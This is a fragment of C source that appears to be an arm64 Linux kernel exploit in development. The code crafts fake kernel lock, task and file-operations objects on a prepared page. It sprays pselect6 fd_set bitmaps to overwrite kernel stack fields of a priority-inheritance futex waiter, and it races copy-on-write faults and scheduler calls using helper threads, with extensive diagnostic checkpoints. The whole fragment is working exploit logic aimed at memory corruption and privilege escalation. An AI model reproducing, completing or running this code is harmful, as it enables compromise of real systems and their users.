#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
  close(locker_fd);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-monitor-exit",
                      atomic_load(&monitor->saw_block), polls);
#endif
  return NULL;
}

void do_readiness_pause_route(void) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-route-start",
                      RMG_DIAG_READINESS_ROUTE_ATTEMPTS, page_base);
#endif
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-route-invalid", page_base, fake_lock);
#endif
    pr_error("readiness-pause route missing page=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  int calls = 0;
  int success = 0;
  int route_verified = 0;
  for (int route_attempt = 1;
       route_attempt <= RMG_DIAG_READINESS_ROUTE_ATTEMPTS;
       route_attempt++) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-attempt-start", route_attempt, page_base);
#endif
    if (route_attempt != 1) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-page-refresh", route_attempt, page_base);
#endif
      if (!page_base || !fake_lock || !fake_fops) {
        cfi_last_step = 34;
        cfi_last_errno = errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("readiness-page-refresh-failed", cfi_last_step,
                            cfi_last_errno);
#endif
        break;
      }
#if RMG_DIAG_PI_WAITER_PIN_EXACT
      /* This route runs in the waiter signal handler. Page preparation pins
       * its caller to CPU 0, so restore an eligible big-core pin before the
       * readiness monitor snapshots the waiter and chooses its own CPU. */
      int retry_waiter_core =
          rmg_diag_select_exact_waiter_cpu("readiness-retry");
      if (retry_waiter_core < 0) {
        int placement_errno = errno ? errno : EINVAL;
        cfi_last_step = 37;
        cfi_last_errno = placement_errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("readiness-retry-pin-stop", route_attempt,
                            placement_errno);
#endif
        pr_warning("no eligible big-core waiter after retry page refresh; "
                   "stopping before pselect errno=%d\n", placement_errno);
        break;
      }
      atomic_store(&route_waiter_core, retry_waiter_core);
      atomic_store(&route_waiter_pin_errno, 0);
      atomic_store_explicit(&route_waiter_pin_ready, 1,
                            memory_order_release);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-retry-pin-ready", route_attempt,
                          retry_waiter_core);
#endif
#endif
      /* Refresh the userspace fd matrix for this page's randomized kernel
       * pointer bitmaps. The initial matrix was prepared before attempt 1;
       * reusing it after page refresh can leave a newly-set fd backed by the
       * read-only /dev/null reservation and make select fail with EBADF. */
      if (!prepare_route_craft()) {
        int craft_errno = errno ? errno : EIO;
        cfi_last_step = 50;
        cfi_last_errno = craft_errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("readiness-retry-craft-failed", route_attempt,
                            craft_errno);
#endif
        pr_warning("route craft rebuild failed after page refresh attempt=%d "
                   "errno=%d; skipping this route attempt\n",
                   route_attempt, craft_errno);
        route_pi_sanitize();
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("readiness-attempt-end", route_attempt, 0);
        rmg_diag_checkpoint("readiness-attempt-status", cfi_last_step,
                            cfi_last_errno);
#endif
        continue;
      }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-retry-craft-ready", route_attempt,
                          page_base);
#endif
    }

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    /* The COW monitor performs the one sched_setattr itself. Stop the
     * generic spinning consumer so it cannot steal the waiter's CPU. */
    atomic_store(&punch_consume_stop, 1);
    atomic_store(&main_route_delay_usec, 0);
    atomic_store(&punch_consume_go, 0);

    /* PSELECT6 GEOMETRY (stack_fds = SP0-0x210):
     * The asm stub uses pselect6 (arm64 has no __NR_select).
     * __arm64_sys_pselect6(0x10) + __do_sys_pselect6(0x90) = 0xA0
     * before core_sys_select(0x1C0), so stack_fds = SP0-0x210.
     *
     *  tree_entry.pc    SP0-0x198 = res_readfds  word 0 -> MUST be 0
     *  tree_entry.right SP0-0x190 = res_readfds  word 1 -> MUST be 0
     *  tree_entry.left  SP0-0x188 = res_readfds  word 2 -> MUST be 0
     *  pi_tree.pc       SP0-0x180 = res_readfds  word 3 -> MUST be 0
     *  pi_tree.right    SP0-0x178 = res_readfds  word 4 -> MUST be 0
     *  pi_tree.left     SP0-0x170 = res_writefds word 0 -> MUST be 0
     *  task             SP0-0x168 = res_writefds word 1 -> SPRAY (fds 64-127 WRITE)
     *  lock             SP0-0x160 = res_writefds word 2 -> SPRAY (fds 128-191 WRITE)
     *  prio             SP0-0x158 = res_writefds word 3 -> SPRAY (fds 192-255 WRITE)
     *
     * Don't watch ANY fds for reading (tree/pi_tree = res_readfds = 0).
     * Watch fds 64-255 for writing (write-ready pipes for task/lock/prio).
     * Don't watch fds 0-63 for writing (pi_tree.left = res_writefds word 0 = 0).
     */
    fd_set in, out, ex;
    FD_ZERO(&in);
    FD_ZERO(&out);
    FD_ZERO(&ex);

    /* WRITE-readiness spray: in_writefds word 1 = fake_task bits (fds 64-127),
     * word 2 = fake_lock bits (fds 128-191), word 3 = prio bits (fds 192-255).
     * The pipe WRITE-ends at those positions are writable (POLLOUT). */
    fdset_put_word(&out, 1, (uint64_t)fake_task);
    fdset_put_word(&out, 2, (uint64_t)fake_lock);
    fdset_put_word(&out, 3, (uint64_t)(page_base + LOCK_OFF + 0x100));

    {
      char m[128];
      int n = snprintf(m, sizeof(m),
          "[OVERLAY] readiness-cow attempt=%d lock=%016zx task=%016zx psel-geom\n",
          route_attempt, fake_lock, fake_task);
      syscall(SYS_write, 2, m, n);
    }

    /* DEBUG: verify the pipe craft before putting the bitmap in a COW map. */
    {
      fd_set test_out;
      memcpy(&test_out, &out, sizeof(test_out));
      struct timeval tv = {0, 0};
      errno = 0;
      int test_ret = select(PSELECT_ROUTE_NFDS, NULL, &test_out, NULL, &tv);
      int test_errno = test_ret < 0 ? errno : 0;
      uint64_t w1 = 0, w2 = 0, w3 = 0;
      memcpy(&w1, (char *)&test_out + 1*8, 8);
      memcpy(&w2, (char *)&test_out + 2*8, 8);
      memcpy(&w3, (char *)&test_out + 3*8, 8);
      uint64_t expected_w3 =
          (uint64_t)(page_base + LOCK_OFF + 0x100);
      int expected_ready_count =
          __builtin_popcountll((unsigned long long)fake_task) +
          __builtin_popcountll((unsigned long long)fake_lock) +
          __builtin_popcountll((unsigned long long)expected_w3);
      unsigned int preflight_mismatch_mask =
          (w1 != (uint64_t)fake_task ? 1U : 0U) |
          (w2 != (uint64_t)fake_lock ? 2U : 0U) |
          (w3 != expected_w3 ? 4U : 0U);
      int preflight_valid = test_ret >= 0 &&
                            test_ret == expected_ready_count &&
                            test_errno == 0 &&
                            preflight_mismatch_mask == 0;
      char dm[384];
      int dn = snprintf(dm, sizeof(dm),
          "[SPRAY-DBG] test select ret=%d w1=%016llx w2=%016llx w3=%016llx\n"
          "            want task=%016llx lock=%016llx prio=%016llx errno=%d "
          "expected_ret=%d mismatch=%x valid=%d\n",
          test_ret, (unsigned long long)w1, (unsigned long long)w2,
          (unsigned long long)w3,
          (unsigned long long)fake_task, (unsigned long long)fake_lock,
          (unsigned long long)expected_w3, test_errno, expected_ready_count,
          preflight_mismatch_mask, preflight_valid);
      syscall(SYS_write, 2, dm, dn);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("fdset-preflight-ret-errno",
                          (unsigned long long)(long long)test_ret,
                          (unsigned long long)test_errno);
      rmg_diag_checkpoint("fdset-preflight-words-1-2", w1, w2);
      rmg_diag_checkpoint("fdset-preflight-word3-task", w3,
                          (unsigned long long)fake_task);
      rmg_diag_checkpoint("fdset-preflight-want-lock-prio",
                          (unsigned long long)fake_lock, expected_w3);
      rmg_diag_checkpoint("fdset-preflight-validation",
                          preflight_valid, preflight_mismatch_mask);
      rmg_diag_checkpoint("fdset-preflight-ready-count",
                          (unsigned long long)(long long)test_ret,
                          (unsigned long long)expected_ready_count);
#endif
#if defined(RMG_DIAG_FDSET_PREFLIGHT_ONLY) && \
    RMG_DIAG_FDSET_PREFLIGHT_ONLY
      cfi_last_step = 43;
      cfi_last_errno = test_errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("fdset-preflight-stop-before-cow", test_ret,
                          test_errno);
#endif
      pr_info("fdset preflight stopped before COW and scheduler stages\n");
      return;
#endif
      if (!preflight_valid) {
        int preflight_error = test_ret < 0 ? test_errno : EPROTO;
        cfi_last_step = 51;
        cfi_last_errno = preflight_error;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("fdset-preflight-rejected",
                            (unsigned long long)(long long)test_ret,
                            (unsigned long long)preflight_error);
#endif
        pr_warning("fdset preflight rejected attempt=%d ret=%d errno=%d "
                   "expected=%d mismatch=%x; skipping COW route\n",
                   route_attempt, test_ret, preflight_error,
                   expected_ready_count, preflight_mismatch_mask);
        route_pi_sanitize();
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
        rmg_diag_checkpoint("readiness-attempt-end", route_attempt, 0);
        rmg_diag_checkpoint("readiness-attempt-status", cfi_last_step,
                            cfi_last_errno);
#endif
        continue;
      }
    }

    int cow_fd = -1;
    size_t cow_len = 0;
    fd_set *cow_out = readiness_map_cow_fdset(&out, &cow_fd, &cow_len);
    struct readiness_cow_ctx cow_ctx = {0};
    cow_ctx.route_attempt = route_attempt;
    atomic_init(&cow_ctx.start, 0);
    atomic_init(&cow_ctx.entered, 0);
    atomic_init(&cow_ctx.tid, 0);
    atomic_init(&cow_ctx.abort, 0);
    atomic_init(&cow_ctx.release_mprotect, 0);
    atomic_init(&cow_ctx.mprotect_started, 0);
    atomic_init(&cow_ctx.stop_mprotect, 0);
    atomic_init(&cow_ctx.done, 0);
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
    atomic_init(&cow_ctx.affinity_ready, 0);
    cow_ctx.affinity_errno = 0;
    cow_ctx.affinity_core = -1;
    cow_ctx.affinity_cpu = -1;
    cow_ctx.affinity_mask = 0;
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-cow-setup-start", route_attempt,
                        cow_len);
#endif
    if (!cow_out || !readiness_prepare_pte_region(&cow_ctx)) {
      cfi_last_step = 35;
      cfi_last_errno = errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-cow-setup-failed", route_attempt,
                          cfi_last_errno);
#endif
      if (cow_out)
        munmap(cow_out, cow_len);
      if (cow_fd >= 0)
        close(cow_fd);
      pr_error("readiness COW setup failed errno=%d\n", cfi_last_errno);
      break;
    }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-cow-setup-done", route_attempt,
                        cow_ctx.region_len);
#endif

    struct readiness_block_monitor monitor = {
#if defined(RMG_DIAG_PI_OWNER_TARGET) && RMG_DIAG_PI_OWNER_TARGET
      .tid = atomic_load_explicit(&pi_owner_tid, memory_order_acquire),
#else
      .tid = atomic_load(&waiter_tid),
#endif
      .seq = route_attempt,
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
      .active_wchan_fd = -1,
      .active_wchan_open_errno = 0,
      .active_wchan_count = 0,
      .active_wchan_truncated = 0,
#endif
#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
      .consumer_tid = rmg_diag_route_consumer_tid(),
      .consumer_stat_fd = -1,
#endif
    };
#if defined(RMG_DIAG_PI_OWNER_TARGET) && RMG_DIAG_PI_OWNER_TARGET
    pr_info("readiness monitor target=pi-owner tid=%d pselect_waiter=%d\n",
            monitor.tid, atomic_load(&waiter_tid));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-monitor-target-pi-owner", monitor.tid,
                        atomic_load(&waiter_tid));
#endif
#endif
#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
    monitor.observer_core = -1;
    monitor.helper_core = -1;
    monitor.pselect_first_state = -1;
    monitor.pselect_last_state = -1;
    monitor.pselect_first_observer_cpu = -1;
    monitor.pselect_last_observer_cpu = -1;
#endif
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
    int soft_dirty_clear_ret = -1;
    int soft_dirty_clear_errno = 0;
    int pagemap_ret = -1;
    int pagemap_errno = 0;
    unsigned long long cow_pagemap_entry = 0;
    int cow_pagemap_before_ret = -1;
    int cow_pagemap_before_errno = 0;
    unsigned long long cow_pagemap_before_entry = 0;
    int soft_dirty_control_write = -1;
    int soft_dirty_control_pagemap_ret = -1;
    int soft_dirty_control_pagemap_errno = 0;
    unsigned long long cow_control_pagemap_entry = 0;
    struct readiness_anon_soft_dirty_probe anon_soft_dirty = {0};
    struct readiness_smaps_snapshot smaps_before = {0};
    struct readiness_smaps_snapshot smaps_after_pselect = {0};
    struct readiness_smaps_snapshot smaps_after_control = {0};
#endif
    atomic_init(&monitor.ready, 0);
    atomic_init(&monitor.armed, 0);
    atomic_init(&monitor.trigger_gate, 0);
    atomic_init(&monitor.runnable_after_gate, 0);
    atomic_init(&monitor.pselect_active, 0);
    atomic_init(&monitor.pre_gate_block, 0);
    atomic_init(&monitor.sample_ready, 0);
    atomic_init(&monitor.stop, 0);
    atomic_init(&monitor.saw_block, 0);
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
    atomic_init(&monitor.payload_snapshot_done, 0);
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
    atomic_init(&monitor.locker_tid, 0);
    atomic_init(&monitor.locker_stat_ready, 0);
    monitor.locker_stat_fd = -1;
    atomic_init(&monitor.pselect_call_started, 0);
#endif
#if defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE)
    atomic_init(&monitor.helper_stat_ready, 0);
    monitor.helper_tid = 0;
    monitor.helper_stat_fd = -1;
    monitor.helper_open_errno = 0;
    monitor.helper_polls = 0;
    monitor.helper_blocked_samples = 0;
    monitor.helper_first_state = 0;
    monitor.helper_last_state = 0;
#endif
#if defined(RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE) && \
    RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE
    monitor.live_d_helper_syscall_captured = 0;
#endif
#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
    monitor.live_d_helper_wchan_captured = 0;
    monitor.helper_wchan_fd = -1;
    monitor.helper_wchan_open_errno = 0;
#endif
#if defined(RMG_DIAG_LIVE_HELPER_PSELECT_SNAPSHOT) && \
    RMG_DIAG_LIVE_HELPER_PSELECT_SNAPSHOT
    monitor.live_pselect_helper_syscall_captured = 0;
    monitor.live_pselect_helper_wchan_captured = 0;
#endif
#if defined(RMG_DIAG_READINESS_STATE_TRACE)
    atomic_init(&monitor.state_trace_count, 0);
#endif
#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
    atomic_init(&monitor.consumer_trace_count, 0);
#endif
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
    readiness_trace_reset();
    long long clear_refs_start_us = readiness_now_us();
    errno = 0;
    soft_dirty_clear_ret = readiness_clear_soft_dirty();
    soft_dirty_clear_errno = soft_dirty_clear_ret == 0 ? 0 : errno;
    long long clear_refs_us = readiness_now_us() - clear_refs_start_us;
    pr_info("readiness clear_refs result=%d errno=%d elapsed_us=%lld\n",
            soft_dirty_clear_ret, soft_dirty_clear_errno, clear_refs_us);
    readiness_read_smaps(cow_out, &smaps_before);
    pr_info("readiness smaps-before result=%d errno=%d anonymous_kb=%llu "
            "private_dirty_kb=%llu\n",
            smaps_before.ret, smaps_before.err,
            smaps_before.anonymous_kb, smaps_before.private_dirty_kb);
    errno = 0;
    cow_pagemap_before_ret = readiness_read_pagemap_entry(
        cow_out, &cow_pagemap_before_entry);
    cow_pagemap_before_errno = cow_pagemap_before_ret == 0 ? 0 : errno;
#endif

    pthread_t mmap_locker;
    pthread_t block_monitor;
    int monitor_started = 0;
    int mmap_locker_started = 0;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-monitor-start", route_attempt,
                        monitor.tid);
#endif
    int thread_err = pthread_create(&block_monitor, NULL,
                                    readiness_block_monitor_thread, &monitor);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    readiness_checkpoint_preserve_errno("readiness-monitor-create-return",
                                        thread_err, route_attempt);
#endif
    if (thread_err == 0) {
      monitor_started = 1;
      while (!atomic_load_explicit(&monitor.ready, memory_order_acquire))
        __asm__ volatile("yield" ::: "memory");
      if (monitor.open_errno)
        thread_err = monitor.open_errno;
#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
      else if (monitor.observer_affinity_errno)
        thread_err = monitor.observer_affinity_errno;
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-monitor-ready", route_attempt,
                          thread_err);
#endif
    }
    if (thread_err == 0) {
      thread_err = pthread_create(&mmap_locker, NULL,
                                  readiness_mmap_lock_thread, &cow_ctx);
#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE)
      rmg_diag_checkpoint("readiness-mmap-locker-create-return",
                          route_attempt, thread_err);
#endif
      if (thread_err == 0) {
        mmap_locker_started = 1;
#if RMG_DIAG_PI_STRICT_PLACEMENT || RMG_PI_DYNAMIC_ROLE_PLACEMENT
        int strict_locker_tid = 0;
        while (!(strict_locker_tid = atomic_load_explicit(
                     &cow_ctx.tid, memory_order_acquire)))
          __asm__ volatile("yield" ::: "memory");
        while (!atomic_load_explicit(&cow_ctx.affinity_ready,
                                     memory_order_acquire))
          __asm__ volatile("yield" ::: "memory");
#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE)
        char affinity_consumed_trace[192];
        snprintf(affinity_consumed_trace, sizeof(affinity_consumed_trace),
                 "tid=%d errno=%d core=%d cpu=%d mask=%016llx",
                 strict_locker_tid, cow_ctx.affinity_errno,
                 cow_ctx.affinity_core, cow_ctx.affinity_cpu,
                 cow_ctx.affinity_mask);
        rmg_diag_checkpoint_text("readiness-mmap-locker-affinity-consumed",
                                 strict_locker_tid,
                                 (unsigned long long)(unsigned int)
                                     cow_ctx.affinity_errno,
                                 affinity_consumed_trace);
#endif
        if (cow_ctx.affinity_errno != 0) {
          thread_err = cow_ctx.affinity_errno;
          int expected = 0;
          atomic_compare_exchange_strong(&route_placement_error,
                                         &expected, thread_err);
          pr_warning("strict PI placement rejected mmap helper tid=%d "
                     "errno=%d\n",
                     strict_locker_tid, thread_err);
        }
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
        int locker_tid = 0;
        while (!(locker_tid = atomic_load_explicit(&cow_ctx.tid,
                                                    memory_order_acquire)))
          __asm__ volatile("yield" ::: "memory");
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
        while (!atomic_load_explicit(&cow_ctx.affinity_ready,
                                     memory_order_acquire))
          __asm__ volatile("yield" ::: "memory");
        if (cow_ctx.affinity_errno != 0)
          thread_err = cow_ctx.affinity_errno;
#endif
        if (thread_err == 0) {
          atomic_store_explicit(&monitor.locker_tid, locker_tid,
                                memory_order_release);
          monitor.locker_stat_fd = readiness_open_task_stat(locker_tid);
          if (monitor.locker_stat_fd < 0) {
            monitor.locker_open_errno = errno;
            thread_err = monitor.locker_open_errno;
          } else {
            atomic_store_explicit(&monitor.locker_stat_ready, 1,
                                  memory_order_release);
            pr_info("readiness monitor task ids waiter=%d mprotect_helper=%d\n",
                    monitor.tid, locker_tid);
          }
        }
#endif
#if defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE)
        if (thread_err == 0) {
          int helper_tid = 0;
          while (!(helper_tid = atomic_load_explicit(&cow_ctx.tid,
                                                      memory_order_acquire)))
            __asm__ volatile("yield" ::: "memory");
          monitor.helper_tid = helper_tid;
          monitor.helper_stat_fd = readiness_open_task_stat(helper_tid);
          if (monitor.helper_stat_fd < 0) {
            monitor.helper_open_errno = errno;
            thread_err = monitor.helper_open_errno;
          } else {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
            rmg_diag_checkpoint("readiness-monitor-helper-open", helper_tid,
                                monitor.helper_stat_fd);
#endif
            atomic_store_explicit(&monitor.helper_stat_ready, 1,
                                  memory_order_release);
            pr_info("readiness monitor task ids waiter=%d mprotect_helper=%d\n",
                    monitor.tid, helper_tid);
          }
        }
#endif
      }
    }
    if (thread_err != 0) {
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
      int expected = 0;
      atomic_compare_exchange_strong(&route_placement_error, &expected,
                                     thread_err);
#endif
      cfi_last_step = 36;
      cfi_last_errno = thread_err;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-thread-setup-failed", route_attempt,
                          thread_err);
#endif
      atomic_store(&monitor.stop, 1);
      if (monitor_started)
        pthread_join(block_monitor, NULL);
#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE)
      rmg_diag_checkpoint("readiness-thread-cleanup-monitor-joined",
                          route_attempt, monitor_started);
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
      readiness_log_block_wchan_snapshot(&monitor);
#endif
      if (mmap_locker_started) {
        atomic_store_explicit(&cow_ctx.abort, 1, memory_order_release);
        atomic_store_explicit(&cow_ctx.start, 1, memory_order_release);
        pthread_join(mmap_locker, NULL);
      }
#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE)
      rmg_diag_checkpoint("readiness-thread-cleanup-locker-joined",
                          route_attempt, mmap_locker_started);
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
      readiness_log_locker_block_wchan_snapshot(&monitor);
#endif
      munmap(cow_ctx.region, cow_ctx.region_len);
#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE)
      rmg_diag_checkpoint("readiness-thread-cleanup-region-unmapped",
                          route_attempt, 0);
#endif
      munmap(cow_out, cow_len);
#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE)
      rmg_diag_checkpoint("readiness-thread-cleanup-out-unmapped",
                          route_attempt, 0);
#endif
      close(cow_fd);
#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE)
      rmg_diag_checkpoint("readiness-thread-cleanup-fd-closed",
                          route_attempt, 0);
#endif
      /* Fail closed for this readiness attempt, but keep the process alive so
       * the interrupted futex waiter can resume and release its PI state. */
      pr_warning("readiness blocker thread failed errno=%d; "
                 "aborting readiness route\n",
                 thread_err);
      break;
    }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-locker-ready", route_attempt, 0);
#endif

    atomic_store_explicit(&cow_ctx.start, 1, memory_order_release);
    while (!atomic_load_explicit(&cow_ctx.entered, memory_order_acquire))
      __asm__ volatile("yield" ::: "memory");
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
    /* Keep the monitor idle during clear_refs/smaps and locker setup. Begin
     * sampling only after the mmap helper is ready, immediately before its
     * mprotect phase and the gated pselect transition. */
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint_defer(1);
#endif
    atomic_store_explicit(&monitor.armed, 1, memory_order_release);
    while (!atomic_load_explicit(&monitor.sample_ready,
                                 memory_order_acquire))
      __asm__ volatile("yield" ::: "memory");
    rmg_diag_checkpoint("readiness-monitor-sample-before-mprotect",
                        monitor.tid, monitor.first_state);
    /* Delayed builds intentionally let pselect enter before the helper's
     * first mmap-lock operation. The sweep keeps the no-delay first route
     * synchronized, then lets the delayed retry routes enter first. */
    atomic_store_explicit(&cow_ctx.release_mprotect, 1,
                          memory_order_release);
#if defined(RMG_DIAG_COW_MPROTECT_DELAY_SWEEP) && \
    RMG_DIAG_COW_MPROTECT_DELAY_SWEEP
    if (route_attempt == 1) {
      while (!atomic_load_explicit(&cow_ctx.mprotect_started,
                                   memory_order_acquire))
        __asm__ volatile("yield" ::: "memory");
    }
#elif !defined(RMG_DIAG_COW_MPROTECT_DELAY_USEC) || \
    RMG_DIAG_COW_MPROTECT_DELAY_USEC <= 0
    while (!atomic_load_explicit(&cow_ctx.mprotect_started,
                                 memory_order_acquire))
      __asm__ volatile("yield" ::: "memory");
#endif
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-cow-entered", route_attempt, 0);
#endif
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
    readiness_trace_mark(READINESS_TRACE_COW_ENTERED, 0);
#endif
    long long headstart_until =
        readiness_now_us() + READINESS_LOCK_HEADSTART_USEC;
    while (readiness_now_us() < headstart_until)
      __asm__ volatile("yield" ::: "memory");

    if (atomic_load_explicit(&monitor.pre_gate_block,
                             memory_order_acquire)) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("readiness-pselect-abort-pre-gate-block",
                          route_attempt, 'D');
#endif
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
      atomic_store_explicit(&cow_ctx.stop_mprotect, 1,
                            memory_order_release);
#endif
      atomic_store_explicit(&monitor.stop, 1, memory_order_release);
      pthread_join(mmap_locker, NULL);
      pthread_join(block_monitor, NULL);
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
      readiness_log_block_wchan_snapshot(&monitor);
      readiness_log_locker_block_wchan_snapshot(&monitor);
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
      readiness_log_locker_monitor_summary(&monitor);
#endif
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
      readiness_trace_flush(route_attempt);
      readiness_mprotect_trace_flush(route_attempt);
      readiness_log_cow_pagemap("pre-pselect", cow_pagemap_before_ret,
                                cow_pagemap_before_errno,
                                cow_pagemap_before_entry);
#endif
      munmap(cow_ctx.region, cow_ctx.region_len);
      munmap(cow_out, cow_len);
      close(cow_fd);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint_defer(0);
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
      readiness_checkpoint_block_sample(&monitor);
      readiness_checkpoint_locker_block_sample(&monitor);
#endif
      rmg_diag_checkpoint("readiness-pselect-abort-pre-gate-block",
                          route_attempt, 'D');
      rmg_diag_checkpoint("readiness-monitor-summary", monitor.polls,
                          monitor.last_state);
      rmg_diag_checkpoint("readiness-mprotect-summary",
                          (unsigned long long)cow_ctx.ret,
                          (unsigned long long)cow_ctx.elapsed_us);
#endif
#if defined(RMG_DIAG_READINESS_STATE_TRACE)
      readiness_monitor_state_flush(&monitor, route_attempt);
#endif
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
      readiness_active_wchan_flush(&monitor, route_attempt);
#endif
      route_pi_sanitize();
      break;
    }

    /* The monitor calls sched_setattr only after /proc reports the waiter
     * in TASK_UNINTERRUPTIBLE, which can only be the blocked COW fault in
     * this ready-pselect path. */
#if !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE
    atomic_store_explicit(&monitor.armed, 1, memory_order_release);
#endif
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
    readiness_trace_mark(READINESS_TRACE_PSELECT_BEFORE, 0);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-pselect-start", route_attempt, page_base);
#endif
    atomic_store_explicit(&monitor.trigger_gate, 1, memory_order_release);
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
    readiness_trace_mark(READINESS_TRACE_TRIGGER_GATE_OPEN, 0);
#endif
